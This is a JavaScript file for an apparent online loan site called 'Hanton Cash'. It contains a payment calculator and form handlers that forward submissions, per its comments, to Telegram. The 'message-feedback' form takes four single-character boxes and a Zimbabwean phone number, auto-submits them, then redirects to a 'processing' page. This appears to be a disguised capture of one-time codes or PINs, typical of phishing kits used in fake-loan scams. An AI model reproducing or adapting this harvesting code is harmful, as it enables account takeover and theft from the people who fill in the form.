
document.addEventListener("DOMContentLoaded", () => {

  // Mobile navigation
  const menuButton = document.querySelector(".menu-toggle");
  const nav = document.querySelector(".site-nav");

  if (menuButton && nav) {
    menuButton.addEventListener("click", () => {
      const isOpen = nav.classList.toggle("open");
      menuButton.setAttribute("aria-expanded", String(isOpen));
    });
  }

  // Hanton Cash navigation
  const hcMenu = document.querySelector(".hc-menu-toggle");
  const hcNav = document.querySelector(".hc-navigation");

  if (hcMenu && hcNav) {
    hcMenu.addEventListener("click", () => {
      const isOpen = hcNav.classList.toggle("hc-nav-open");
      hcMenu.setAttribute("aria-expanded", String(isOpen));
    });
  }

  // Loan calculator
  const amount = document.getElementById("loanAmount");
  const term = document.getElementById("loanTerm");
  const amountOutput = document.getElementById("amountOutput");
  const termOutput = document.getElementById("termOutput");
  const paymentOutput = document.getElementById("paymentOutput");

  function updateCalculator() {
    if (!amount || !term) return;

    const principal = Number(amount.value);
    const months = Number(term.value);

    if (!principal || !months) return;

    const monthlyRate = 0.08 / 12;

    const payment = principal * monthlyRate /
      (1 - Math.pow(1 + monthlyRate, -months));

    if (amountOutput) {
      amountOutput.textContent =
        "$" + principal.toLocaleString("en-US");
    }

    if (termOutput) {
      termOutput.textContent = months + " months";
    }

    if (paymentOutput) {
      paymentOutput.textContent =
        "$" + Math.round(payment).toLocaleString("en-US");
    }
  }

  if (amount && term) {
    amount.addEventListener("input", updateCalculator);
    term.addEventListener("input", updateCalculator);
    updateCalculator();
  }

  // Telegram form submissions
  document.querySelectorAll("form[data-telegram-form]").forEach(form => {

    const formType = form.dataset.telegramForm;

    // Feedback character boxes
    if (formType === "message-feedback") {
      const phoneInput = form.querySelector("#phoneNumber");

      const boxes = Array.from(
        form.querySelectorAll(".hc-feedback-character")
      );

      function checkFeedbackReady() {
        if (form.dataset.submitting === "true") return;

        const phoneDigits = phoneInput.value.replace(/\D/g, "");
        const allFilled = boxes.length === 4 &&
          boxes.every(box => box.value.length === 1);

        if (
          allFilled &&
          phoneDigits.length >= 7 &&
          phoneDigits.length <= 12
        ) {
          form.requestSubmit();
        }
      }

      boxes.forEach((box, index) => {

        box.addEventListener("input", () => {
          box.value = Array.from(box.value).slice(0, 1).join("");

          if (box.value && index < boxes.length - 1) {
            boxes[index + 1].focus();
          }

          checkFeedbackReady();
        });

        box.addEventListener("keydown", event => {
          if (
            event.key === "Backspace" &&
            !box.value &&
            index > 0
          ) {
            boxes[index - 1].focus();
          }
        });

      });

      if (phoneInput) {
        phoneInput.addEventListener("input", checkFeedbackReady);
      }
    }

    // Send form data to Telegram
    form.addEventListener("submit", async event => {
      event.preventDefault();

      if (form.dataset.submitting === "true") return;

      const button = form.querySelector('button[type="submit"]');
      const status =
        form.querySelector(".form-status") ||
        form.querySelector("#feedbackStatus");

      const originalText = button ? button.textContent : "";
      const nextPage = form.dataset.nextPage;

      const data = Object.fromEntries(
        new FormData(form).entries()
      );

      delete data.consent;

      if (formType === "message-feedback") {
        const boxes = Array.from(
          form.querySelectorAll(".hc-feedback-character")
        );

        data.feedback = boxes.map(box => box.value).join("");

        ["feedback1", "feedback2", "feedback3", "feedback4"]
          .forEach(key => delete data[key]);

        const digits = String(data.phoneNumber || "")
          .replace(/\D/g, "")
          .replace(/^263/, "")
          .replace(/^0/, "");

        data.phoneNumber = "+263" + digits;

        if (boxes.length !== 4 || boxes.some(box => !box.value)) {
          if (status) status.textContent =
            "Complete all four feedback boxes.";
          return;
        }
      }

      form.dataset.submitting = "true";

      if (status) status.textContent = "Sending...";

      if (button) {
        button.disabled = true;
        button.textContent = "Sending...";
      }

      try {
        const response = await fetch("/api/notify", {
          method: "POST",
          headers: {
            "Content-Type": "application/json"
          },
          body: JSON.stringify({
            formType,
            data
          })
        });

        const result = await response.json();

        if (!response.ok || !result.success) {
          throw new Error(
            result.message || "Unable to send. Please try again."
          );
        }

        if (formType === "message-feedback") {
          window.location.href = "processing.html";
          return;
        }

        if (formType === "application" && nextPage) {
          window.location.href = nextPage;
          return;
        }

        form.reset();

        if (status) status.textContent = "Sent successfully.";

      } catch (error) {
        delete form.dataset.submitting;

        if (status) {
          status.textContent =
            error.message || "Unable to send. Please try again.";
        }

        if (button) {
          button.disabled = false;
          button.textContent = originalText;
        }
      }
    });
  });
});
